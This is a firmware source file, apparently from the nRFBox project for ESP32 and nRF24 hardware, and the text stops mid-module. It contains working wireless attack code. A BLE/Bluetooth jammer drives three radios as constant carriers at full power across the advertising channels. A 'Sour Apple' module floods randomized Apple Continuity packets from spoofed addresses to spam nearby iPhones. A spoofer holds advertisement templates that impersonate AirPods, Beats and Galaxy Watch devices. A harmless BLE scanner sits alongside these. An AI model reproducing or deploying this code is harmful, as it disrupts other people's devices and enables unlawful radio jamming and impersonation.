/* ____________________________
   This software is licensed under the MIT License:
   https://github.com/cifertech/nrfbox
   ________________________________________ */

#include "config.h"
#include "graphics.h"
#include <string.h>
#include <stdio.h>
#include <ctype.h>

static bool addrEqualIgnoreCase(const char* a, const char* b) {
  if (!a || !b) return false;
  while (*a && *b) {
    if (tolower((unsigned char)*a) != tolower((unsigned char)*b)) return false;
    a++;
    b++;
  }
  return *a == '\0' && *b == '\0';
}

static void setBleRandomAddress(BLEAdvertising *adv, uint8_t addr[6]) {
  (void)adv;
  BLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);
  BLEDevice::setOwnAddr(addr);
}

namespace BleJammer {

  enum OperationMode { DEACTIVE_MODE, BLE_MODULE, Bluetooth_MODULE };
  OperationMode currentMode = DEACTIVE_MODE;

  const byte bluetooth_channels[] = {32, 34, 46, 48, 50, 52, 0, 1, 2, 4, 6, 8, 22, 24, 26, 28, 30, 74, 76, 78, 80};
  const byte ble_channels[] = {2, 26, 80};

  byte channelGroup1[] = {2, 5, 8, 11};
  byte channelGroup2[] = {26, 29, 32, 35};
  byte channelGroup3[] = {80, 83, 86, 89};

  UiEventLog eventLog;

  static const char* modeName(OperationMode m) {
    if (m == BLE_MODULE) return "BLE";
    if (m == Bluetooth_MODULE) return "BT";
    return "OFF";
  }

  void configureRadio(RF24 &radio, const byte* channels, size_t size) {
    configureNrf(radio);
    for (size_t i = 0; i < size; i++) {
      radio.setChannel(channels[i]);
      radio.startConstCarrier(RF24_PA_MAX, channels[i]);
    }
  }

  void initializeRadiosMultiMode() {
    claimRadioSpi();
    if (RadioA.begin()) configureRadio(RadioA, channelGroup1, sizeof(channelGroup1));
    if (RadioB.begin()) configureRadio(RadioB, channelGroup2, sizeof(channelGroup2));
    if (RadioC.begin()) configureRadio(RadioC, channelGroup3, sizeof(channelGroup3));
  }

  void initializeRadios() {
    if (currentMode != DEACTIVE_MODE) {
      initializeRadiosMultiMode();
    } else {
      RadioA.powerDown();
      RadioB.powerDown();
      RadioC.powerDown();
      delay(50);
    }
  }

  void updateOLED() {
    u8g2.clearBuffer();
    uiResetChrome();
    drawScreenHeader("BLE Jammer", "RF");
    drawToolbarCues(UI_CONTENT_TOP + 10, currentMode != DEACTIVE_MODE, modeName(currentMode));

    char line[28];
    snprintf(line, sizeof(line), "R1 %s  R2 %s  R3 %s",
             RadioA.isChipConnected() ? "OK" : "--",
             RadioB.isChipConnected() ? "OK" : "--",
             RadioC.isChipConnected() ? "OK" : "--");
    u8g2.setFont(u8g2_font_5x7_tf);
    u8g2.drawStr(4, UI_CONTENT_TOP + 26, line);

    drawPanelFrame(2, UI_CONTENT_TOP + 32, UI_W - 4, 68);
    eventLog.draw(UI_CONTENT_TOP + 44, 10);

    drawScreenFooter("SEL cycle  L/R mode");
    displayFlush();
  }

  void applyModeUi() {
    initializeRadios();
    char msg[28];
    snprintf(msg, sizeof(msg), "MODE -> %s", modeName(currentMode));
    eventLog.push(msg);
    if (currentMode == DEACTIVE_MODE) eventLog.push("[OFF] radios down");
    else eventLog.push("[ON] jamming");
    updateOLED();
    setNeoPixelColour(currentMode == DEACTIVE_MODE ? "0" :
                      (currentMode == BLE_MODULE ? "purple" : "red"));
  }

  void cycleMode(int dir) {
    currentMode = static_cast<OperationMode>((currentMode + dir + 3) % 3);
    applyModeUi();
  }

  void blejammerSetup() {
    esp_bt_controller_deinit();
    esp_wifi_stop();
    esp_wifi_deinit();
    esp_wifi_disconnect();

    uiButtonsBegin();

    eventLog.clear();
    eventLog.push("BLE Jammer ready");
    eventLog.push("SEL: cycle OFF/BLE/BT");
    eventLog.push("L/R: MODE +/-");
    currentMode = DEACTIVE_MODE;
    initializeRadios();
    updateOLED();
    setNeoPixelColour("0");
  }

  void blejammerLoop() {

    if (uiButtonEdge(BUTTON_SELECT_PIN)) {
      cycleMode(+1);
    } else if (uiButtonEdge(BTN_PIN_RIGHT)) {
      cycleMode(+1);
    } else if (uiButtonEdge(BTN_PIN_LEFT)) {
      cycleMode(-1);
    }

    if (currentMode == BLE_MODULE) {
      int randomIndex = random(0, (int)(sizeof(ble_channels) / sizeof(ble_channels[0])));
      byte channel = ble_channels[randomIndex];
      RadioA.setChannel(channel);
      RadioB.setChannel(channel);
      RadioC.setChannel(channel);
    } else if (currentMode == Bluetooth_MODULE) {
      int randomIndex = random(0, (int)(sizeof(bluetooth_channels) / sizeof(bluetooth_channels[0])));
      byte channel = bluetooth_channels[randomIndex];
      RadioA.setChannel(channel);
      RadioB.setChannel(channel);
      RadioC.setChannel(channel);
    }
  }
}

namespace BleScan {

BLEScan* scan = nullptr;

int selectedIndex = 0;
int currentPage = 0;
bool showDetails = false;
bool scanComplete = false;
bool fullRedraw = true;
int lastDrawnIndex = -1;
int lastDrawnPage = -1;

static constexpr int kMaxDevices = 64;
struct BleDev {
  char name[16];
  char addr[20];
  int8_t rssi;
};
static BleDev s_devs[kMaxDevices];
static int s_devCount = 0;

static constexpr int kRssiHistLen = 56;
static int8_t s_rssiHist[kRssiHistLen];
static int s_rssiCount = 0;
static int s_rssiHead = 0;
static bool s_liveActive = false;
static uint32_t s_liveLastMs = 0;
static constexpr uint32_t kLiveRedrawMs = 350;
static char s_liveWantAddr[20] = "";
static volatile int8_t s_livePendingRssi = -100;
static volatile bool s_liveRssiDirty = false;
static bool s_liveScanRunning = false;

class BleDetailRssiCallbacks : public BLEAdvertisedDeviceCallbacks {
  void onResult(BLEAdvertisedDevice advertisedDevice) {
    if (!s_liveActive || s_liveWantAddr[0] == '\0') return;
    String a = advertisedDevice.getAddress().toString();
    if (!addrEqualIgnoreCase(a.c_str(), s_liveWantAddr)) return;
    s_livePendingRssi = (int8_t)advertisedDevice.getRSSI();
    s_liveRssiDirty = true;
  }
};
static BleDetailRssiCallbacks s_detailRssiCb;

static void bleLiveScanDone(BLEScanResults) {

  if (s_liveActive && showDetails && scan) {
    scan->start(0, bleLiveScanDone, true);
    s_liveScanRunning = true;
  } else {
    s_liveScanRunning = false;
  }
}

static void clearDeviceCache() {
  s_devCount = 0;
  memset(s_devs, 0, sizeof(s_devs));
}

static void ingestScanResults(BLEScanResults* src) {
  clearDeviceCache();
  if (src == nullptr) return;
  const int n = src->getCount();
  for (int i = 0; i < n && s_devCount < kMaxDevices; i++) {
    BLEAdvertisedDevice d = src->getDevice(i);
    BleDev& out = s_devs[s_devCount];

    String name = d.getName();
    if (name.length() == 0) name = "No Name";
    if (name.length() > (unsigned)(sizeof(out.name) - 1)) {
      name = name.substring(0, sizeof(out.name) - 1);
    }
    strncpy(out.name, name.c_str(), sizeof(out.name) - 1);
    out.name[sizeof(out.name) - 1] = '\0';

    String addr = d.getAddress().toString();
    if (addr.length() > (unsigned)(sizeof(out.addr) - 1)) {
      addr = addr.substring(0, sizeof(out.addr) - 1);
    }
    strncpy(out.addr, addr.c_str(), sizeof(out.addr) - 1);
    out.addr[sizeof(out.addr) - 1] = '\0';

    out.rssi = (int8_t)d.getRSSI();
    s_devCount++;
  }
}

static bool snapshotSelectedDevice() {
  if (selectedIndex < 0 || selectedIndex >= s_devCount) return false;

  return true;
}

static int rowsPerPage() { return scanRowsPerPage(); }
static int rowPitch() { return scanListRowPitch(); }

static int totalPages(int count) {
  int r = rowsPerPage();
  if (count <= 0) return 1;
  return (count + r - 1) / r;
}

static void clampPage(int count) {
  int r = rowsPerPage();
  if (selectedIndex < 0) selectedIndex = 0;
  if (count > 0 && selectedIndex >= count) selectedIndex = count - 1;
  currentPage = count > 0 ? selectedIndex / r : 0;
}

static void stopLiveRssiScan() {
  s_liveActive = false;
  s_liveRssiDirty = false;
  s_liveWantAddr[0] = '\0';
  if (scan && s_liveScanRunning) {
    scan->stop();
    s_liveScanRunning = false;
  }
  if (scan) {
    scan->setAdvertisedDeviceCallbacks(nullptr);
  }
}

static void startLiveRssiScan(const char* addr) {
  if (!scan || !addr || !addr[0]) return;
  stopLiveRssiScan();
  strncpy(s_liveWantAddr, addr, sizeof(s_liveWantAddr) - 1);
  s_liveWantAddr[sizeof(s_liveWantAddr) - 1] = '\0';
  s_liveActive = true;
  s_liveRssiDirty = false;
  s_liveLastMs = millis();

  scan->setAdvertisedDeviceCallbacks(&s_detailRssiCb, true);
  scan->setActiveScan(true);

  scan->start(0, bleLiveScanDone, false);
  s_liveScanRunning = true;
}

static void liveRssiReset() {
  s_rssiCount = 0;
  s_rssiHead = 0;
  s_liveRssiDirty = false;
  memset(s_rssiHist, (int8_t)-100, sizeof(s_rssiHist));
}

static void liveRssiPush(int rssi) {
  s_rssiHist[s_rssiHead] = (int8_t)rssi;
  s_rssiHead = (s_rssiHead + 1) % kRssiHistLen;
  if (s_rssiCount < kRssiHistLen) s_rssiCount++;
}

static void startScan() {
  showDetails = false;
  stopLiveRssiScan();
  liveRssiReset();
  clearDeviceCache();
  if (!scan) {
    BLEDevice::init("");
    scan = BLEDevice::getScan();
    scan->setActiveScan(true);
  }
  scan->setAdvertisedDeviceCallbacks(nullptr);
  scan->stop();


  static constexpr int kSeg = 5;
  scan->clearResults();
  BLEScanResults* last = nullptr;
  for (int i = 0; i < kSeg; i++) {
    int pct = ((i + 1) * 100) / kSeg;
    drawScanAnimation("BLE Scan", i * 3, pct);
    if (buttonExitPressed()) {
      current_screen = 0;
      scanComplete = false;
      return;
    }
    last = scan->start(1, i > 0);
    if (last == nullptr) last = scan->getResults();
    drawScanAnimation("BLE Scan", i * 3 + 1, pct);
  }


  ingestScanResults(last != nullptr ? last : scan->getResults());

  scanComplete = true;
  selectedIndex = 0;
  currentPage = 0;
  fullRedraw = true;
  lastDrawnIndex = -1;
  lastDrawnPage = -1;
  setNeoPixelColour("orange");
}

static const char* deviceNameAt(int idx) {
  if (idx < 0 || idx >= s_devCount) return "No Name";
  return s_devs[idx].name;
}

static void drawListFull(int deviceCount) {
  u8g2.clearBuffer();
  uiResetChrome();
  char countText[12];
  snprintf(countText, sizeof(countText), "%d", deviceCount);
  drawScreenHeader("BLE Scan", countText);
  drawPageBanner(UI_CONTENT_TOP + 8, "Devices", currentPage + 1, totalPages(deviceCount));

  if (deviceCount <= 0) {
    u8g2.setFont(u8g2_font_5x7_tf);
    u8g2.drawStr(10, 60, "No devices found.");
    u8g2.drawStr(10, 72, "LEFT = Rescan");
  } else {
    int r = rowsPerPage();
    int pitch = rowPitch();
    int start = currentPage * r;
    for (int i = 0; i < r; i++) {
      int idx = start + i;
      if (idx >= deviceCount) break;
      int y = UI_CONTENT_TOP + 22 + i * pitch;
      drawBleListRow(y, idx == selectedIndex, deviceNameAt(idx), s_devs[idx].rssi);
    }
  }
  drawScreenFooter("L rescan  SEL detail");
  displayFlush();
  lastDrawnIndex = selectedIndex;
  lastDrawnPage = currentPage;
  fullRedraw = false;
}

static void drawListDirty(int deviceCount) {
  if (fullRedraw || lastDrawnPage != currentPage || deviceCount <= 0) {
    drawListFull(deviceCount);
    return;
  }
  int r = rowsPerPage();
  int pitch = rowPitch();
  int start = currentPage * r;
  auto paintRow = [&](int idx) {
    if (idx < start || idx >= start + r || idx >= deviceCount) return;
    int row = idx - start;
    int y = UI_CONTENT_TOP + 22 + row * pitch;
    u8g2.setDrawColor(0);
    u8g2.drawBox(2, y - 8, 122, pitch > 11 ? pitch : 11);
    u8g2.setDrawColor(1);
    drawBleListRow(y, idx == selectedIndex, deviceNameAt(idx), s_devs[idx].rssi);
  };
  if (lastDrawnIndex != selectedIndex) {
    paintRow(lastDrawnIndex);
    paintRow(selectedIndex);
    lastDrawnIndex = selectedIndex;
    char countText[12];
    snprintf(countText, sizeof(countText), "%d", deviceCount);
    drawScreenHeader("BLE Scan", countText);
    drawScreenFooter("L rescan  SEL detail");
  displayFlush();
}
}

static void drawDetails() {
  if (selectedIndex < 0 || selectedIndex >= s_devCount) return;
  const BleDev& dev = s_devs[selectedIndex];

  u8g2.clearBuffer();
  uiResetChrome();

  const int liveRssi = (s_rssiCount > 0)
                           ? (int)s_rssiHist[(s_rssiHead + kRssiHistLen - 1) % kRssiHistLen]
                           : (int)dev.rssi;
  char rssiHead[12];
  snprintf(rssiHead, sizeof(rssiHead), "%d dBm", liveRssi);
  drawScreenHeader("Device", rssiHead);

  char nameShow[16];
  strncpy(nameShow, dev.name, sizeof(nameShow) - 1);
  nameShow[sizeof(nameShow) - 1] = '\0';
  if (strlen(nameShow) > 14) nameShow[14] = '\0';

  char rssiVal[12];
  snprintf(rssiVal, sizeof(rssiVal), "%d", liveRssi);

  drawDetailLine(26, "Name", nameShow);
  drawDetailBlock(36, "Addr", dev.addr);
  drawDetailLine(58, "RSSI", rssiVal);
  drawRssiHistory(4, 68, 120, 38, s_rssiHist, kRssiHistLen, s_rssiHead, s_rssiCount);
  drawScreenFooter("LEFT back  live RSSI");
  displayFlush();
}

static void liveRssiTick() {
  if (!showDetails || !s_liveActive) return;

  bool dirty = false;
  if (s_liveRssiDirty) {
    noInterrupts();
    const int8_t rssi = s_livePendingRssi;
    s_liveRssiDirty = false;
    interrupts();
    if (selectedIndex >= 0 && selectedIndex < s_devCount) {
      s_devs[selectedIndex].rssi = rssi;
    }
    liveRssiPush(rssi);
    dirty = true;
  }

  const uint32_t now = millis();
  if (dirty || (now - s_liveLastMs >= kLiveRedrawMs)) {
    s_liveLastMs = now;

    if (!dirty && s_rssiCount > 0) {
      liveRssiPush(s_rssiHist[(s_rssiHead + kRssiHistLen - 1) % kRssiHistLen]);
    }
    drawDetails();
  }
}

void blescanSetup() {
  u8g2.setFont(u8g2_font_6x10_tr);
  uiButtonsBegin();

  BLEDevice::init("");
  scan = BLEDevice::getScan();
  scan->setActiveScan(true);
  startScan();
  drawListFull(s_devCount);
}

void blescanLoop() {
  if (buttonExitPressed() || current_screen == 0) {
    stopLiveRssiScan();
    showDetails = false;
    current_screen = 0;
    return;
  }

  int deviceCount = scanComplete ? s_devCount : 0;

  if (uiButtonEdge(BUTTON_UP_PIN)) {
    if (!showDetails && selectedIndex > 0) {
      selectedIndex--;
      clampPage(deviceCount);
    }
  } else if (uiButtonEdge(BUTTON_DOWN_PIN)) {
    if (!showDetails && selectedIndex < deviceCount - 1) {
      selectedIndex++;
      clampPage(deviceCount);
    }
  } else if (uiButtonEdge(BTN_PIN_RIGHT) || uiButtonEdge(BUTTON_SELECT_PIN)) {
    if (!showDetails && deviceCount > 0) {
      if (snapshotSelectedDevice()) {
        showDetails = true;
        liveRssiReset();
        liveRssiPush(s_devs[selectedIndex].rssi);
        fullRedraw = true;
        startLiveRssiScan(s_devs[selectedIndex].addr);
      }
    }
  } else if (uiButtonEdge(BTN_PIN_LEFT)) {
    if (showDetails) {
      stopLiveRssiScan();
      showDetails = false;
      fullRedraw = true;
    } else {
      startScan();
      deviceCount = s_devCount;
    }
  }

  if (showDetails) {
    if (fullRedraw) {
      fullRedraw = false;
      drawDetails();
    }
    liveRssiTick();
    return;
  }

  if (fullRedraw || lastDrawnPage != currentPage) {
    drawListFull(deviceCount);
  } else if (lastDrawnIndex != selectedIndex) {
    drawListDirty(deviceCount);
  }
}
}

namespace SourApple {

static std::string device_uuid = "00003082-0000-1000-9000-00805f9b34fb";
static BLEAdvertising* Advertising = nullptr;
static uint8_t packet[17];

static constexpr int LOG_LINES = 4;
static constexpr int LOG_W = 26;
static constexpr int LOG_LINE_H = 9;
static char s_log[LOG_LINES][LOG_W];
static uint8_t s_logCount = 0;
static uint32_t s_pktCount = 0;
static uint32_t s_lineNumber = 1;
static uint8_t s_lastAction = 0;
static bool s_running = false;
static bool s_dirty = true;
static unsigned long s_lastBurstMs = 0;
static unsigned long s_windowStartMs = 0;
static uint16_t s_windowPkts = 0;
static uint16_t s_pps = 0;

static const uint16_t kDelayOpts[] = {20, 40, 80, 120, 200};
static constexpr int kDelayCount = 5;
static int s_delayIdx = 1;

static void logClear() {
  s_logCount = 0;
  for (int i = 0; i < LOG_LINES; i++) s_log[i][0] = '\0';
  s_dirty = true;
}

static void logPush(const char* text) {
  if (s_logCount >= LOG_LINES) {
    for (int i = 0; i < LOG_LINES - 1; i++) {
      memcpy(s_log[i], s_log[i + 1], LOG_W);
    }
    s_logCount = LOG_LINES - 1;
  }
  strncpy(s_log[s_logCount], text ? text : "", LOG_W - 1);
  s_log[s_logCount][LOG_W - 1] = '\0';
  s_logCount++;
  s_dirty = true;
}

static void stopAdvertising() {
  if (Advertising) Advertising->stop();
  s_running = false;
  s_dirty = true;
  setNeoPixelColour("null");
}

static void updateDisplay() {
  u8g2.clearBuffer();
  uiResetChrome();
  drawScreenHeader("Sour Apple", s_running ? "LIVE" : "IDLE");


  u8g2.setFont(u8g2_font_6x10_tf);
  const char* hero = "Apple Continuity";
  u8g2.drawStr((UI_W - u8g2.getUTF8Width(hero)) / 2, UI_CONTENT_TOP + 10, hero);


  const int badgeY = UI_CONTENT_TOP + 14;
  u8g2.setFont(u8g2_font_5x7_tf);
  if (s_running) {
    u8g2.drawBox(2, badgeY, UI_W - 4, 12);
    u8g2.setDrawColor(0);
    const char* live = "BROADCASTING";
    u8g2.drawStr((UI_W - u8g2.getUTF8Width(live)) / 2, badgeY + 9, live);
    u8g2.setDrawColor(1);
  } else {
    u8g2.drawFrame(2, badgeY, UI_W - 4, 12);
    const char* idle = "IDLE";
    u8g2.drawStr((UI_W - u8g2.getUTF8Width(idle)) / 2, badgeY + 9, idle);
  }


  char stats[36];
  snprintf(stats, sizeof(stats), "Pkts %lu  %up/s  act %02X",
           (unsigned long)s_pktCount, (unsigned)s_pps, (unsigned)s_lastAction);
  u8g2.drawStr(4, UI_CONTENT_TOP + 38, stats);
  char rate[20];
  snprintf(rate, sizeof(rate), "Rate %ums", (unsigned)kDelayOpts[s_delayIdx]);
  u8g2.drawStr(4, UI_CONTENT_TOP + 48, rate);

  u8g2.drawHLine(4, UI_CONTENT_TOP + 52, UI_W - 8);


  u8g2.setFont(u8g2_font_5x7_tf);
  u8g2.drawStr(4, UI_CONTENT_TOP + 62, "Activity");
  const int logBase = UI_CONTENT_TOP + 72;
  const int maxBaseline = UI_CONTENT_BOTTOM - 2;
  if (s_logCount == 0) {
    u8g2.drawStr(4, logBase, "(no packets yet)");
  } else {
    for (uint8_t i = 0; i < s_logCount; i++) {
      const int y = logBase + (int)i * LOG_LINE_H;
      if (y > maxBaseline) break;
      u8g2.drawStr(4, y, s_log[i]);
    }
  }

  drawScreenFooter(s_running ? "SEL stop  L/R rate" : "SEL start  L/R rate");
  displayFlushThrottled(80);
  s_dirty = false;
}

static void pushPacketLog() {
  char line[LOG_W];
  snprintf(line, sizeof(line), "%lu 0x%02X 0x%02X%02X 0x%02X",
           (unsigned long)s_lineNumber,
           (unsigned)packet[1],
           (unsigned)packet[2], (unsigned)packet[3],
           (unsigned)packet[7]);
  s_lineNumber++;
  s_lastAction = packet[7];
  logPush(line);
}

static BLEAdvertisementData getOAdvertisementData() {
  BLEAdvertisementData advertisementData = BLEAdvertisementData();
  uint8_t i = 0;

  packet[i++] = 16;
  packet[i++] = 0xFF;
  packet[i++] = 0x4C;
  packet[i++] = 0x00;
  packet[i++] = 0x0F;
  packet[i++] = 0x05;
  packet[i++] = 0xC1;
  const uint8_t types[] = {0x27, 0x09, 0x02, 0x1e, 0x2b, 0x2d, 0x2f, 0x01, 0x06, 0x20, 0xc0};
  packet[i++] = types[rand() % sizeof(types)];
  esp_fill_random(&packet[i], 3);
  i += 3;
  packet[i++] = 0x00;
  packet[i++] = 0x00;
  packet[i++] = 0x10;
  esp_fill_random(&packet[i], 3);

  advertisementData.addData((char*)packet, 17);
  return advertisementData;
}

static void sendBurst() {
  if (!Advertising) return;

  esp_bd_addr_t dummy_addr = {0};
  for (int i = 0; i < 6; i++) {
    dummy_addr[i] = (uint8_t)random(256);
    if (i == 0) dummy_addr[i] |= 0xF0;
  }

  BLEAdvertisementData oAdvertisementData = getOAdvertisementData();
  setBleRandomAddress(Advertising, dummy_addr);
  Advertising->addServiceUUID(device_uuid.c_str());
  Advertising->setAdvertisementData(oAdvertisementData);
  Advertising->setMinInterval(0x20);
  Advertising->setMaxInterval(0x20);
  Advertising->setMinPreferred(0x20);
  Advertising->setMaxPreferred(0x20);
  Advertising->start();

  s_pktCount++;
  s_windowPkts++;
  pushPacketLog();
}

static void toggleRunning() {
  if (s_running) {
    stopAdvertising();
    logPush("[*] stopped");
  } else {
    s_running = true;
    s_windowStartMs = millis();
    s_windowPkts = 0;
    s_lastBurstMs = 0;
    logPush("[*] started");
    setNeoPixelColour("red");
    s_dirty = true;
  }
}

void sourappleSetup() {
  s_pktCount = 0;
  s_lineNumber = 1;
  s_lastAction = 0;
  s_pps = 0;
  s_running = false;
  s_delayIdx = 1;
  s_lastBurstMs = 0;
  s_windowStartMs = millis();
  s_windowPkts = 0;
  logClear();

  uiButtonsBegin();

  BLEDevice::init("nRF-BOX");
  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_DEFAULT, ESP_PWR_LVL_P9);
  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);
  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_SCAN, ESP_PWR_LVL_P9);

  BLEServer* pServer = BLEDevice::createServer();
  Advertising = pServer->getAdvertising();

  esp_bd_addr_t null_addr = {0xFE, 0xED, 0xC0, 0xFF, 0xEE, 0x69};
  setBleRandomAddress(Advertising, null_addr);

  logPush("Ready - SEL to start");
  updateDisplay();
  setNeoPixelColour("null");
}

void sourappleLoop() {
  if (buttonExitPressed() || current_screen == 0) {
    stopAdvertising();
    current_screen = 0;
    return;
  }

  unsigned long now = millis();
  if (uiButtonEdge(BUTTON_SELECT_PIN)) {
    toggleRunning();
  } else if (uiButtonEdge(BTN_PIN_LEFT)) {
    if (s_delayIdx > 0) s_delayIdx--;
    char msg[LOG_W];
    snprintf(msg, sizeof(msg), "Rate %ums", (unsigned)kDelayOpts[s_delayIdx]);
    logPush(msg);
  } else if (uiButtonEdge(BTN_PIN_RIGHT)) {
    if (s_delayIdx < kDelayCount - 1) s_delayIdx++;
    char msg[LOG_W];
    snprintf(msg, sizeof(msg), "Rate %ums", (unsigned)kDelayOpts[s_delayIdx]);
    logPush(msg);
  }


  if (now - s_windowStartMs >= 1000) {
    s_pps = s_windowPkts;
    s_windowPkts = 0;
    s_windowStartMs = now;
    s_dirty = true;
  }

  if (s_running) {
    if (now - s_lastBurstMs >= kDelayOpts[s_delayIdx]) {
      s_lastBurstMs = now;
      sendBurst();
    }
    setNeoPixelColour("red");
  }

  if (s_dirty) updateDisplay();
}

}

namespace Spoofer {

  BLEAdvertising *pAdvertising;
  std::string devices_uuid = "00003082-0000-1000-9000-00805f9b34fb";

  int menuIndex = 0;
  const char* menuItems[] = {"Device", "Adv Type", "Advertise"};
  const int menuSize = 3;

  const char* deviceNames[] = {
    "Airpods", "Airpods Pro", "Airpods Max", "Airpods Gen 2", "Airpods Gen 3",
    "Airpods Pro Gen 2", "PowerBeats", "PowerBeats Pro", "Beats Solo Pro",
    "Beats Studio Buds", "Beats Flex", "Beats X", "Beats Solo 3",
    "Beats Studio 3", "Beats Studio Pro", "Beats Fit Pro", "Beats Studio Buds+",
    "Galaxy Watch 4", "Galaxy Watch 5", "Galaxy Watch 6", "Google Smart Ctrl"
  };
  const int deviceCount = 21;

  const char* advTypes[] = {"IND", "D-HIGH", "SCAN", "NONCONN", "D-LOW"};
  const int advTypeCount = 5;

  uint32_t delayMillisecond = 1000;
  bool isAdvertising = false;
  int deviceType = 1;
  int advType = 1;
  int device_index = 0;


  const uint8_t DEVICES[][31] = {
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x02, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x0e, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x0a, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x0f, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x13, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x14, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x03, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x0b, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x0c, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x11, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x10, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x05, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x06, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x09, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x17, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x12, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
    {0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x16, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00}
  };


  struct WatchModel {
    uint8_t value;
    const char* name;
  };
  const WatchModel samsungModels[] = {
    {0x01, "Galaxy Watch 4"},
    {0x02, "Galaxy Watch 5"},
    {0x03, "Galaxy Watch 6"}
  };
  const uint8_t samsungModelCount = 3;
  const uint8_t SAMSUNG_ADV_SIZE = 15;
  const uint16_t SAMSUNG_COMPANY_ID = 0x0075;
  const uint8_t SAMSUNG_ADV_TEMPLATE[SAMSUNG_ADV_SIZE] = {
    14, 0xFF, 0x75, 0x00, 0x01, 0x00, 0x02, 0x00, 0x01, 0x01, 0xFF, 0x00, 0x00, 0x43, 0x00
  };


  const uint8_t GOOGLE_ADV_SIZE = 14;
  const uint16_t GOOGLE_FAST_PAIR_ID = 0xFE2C;
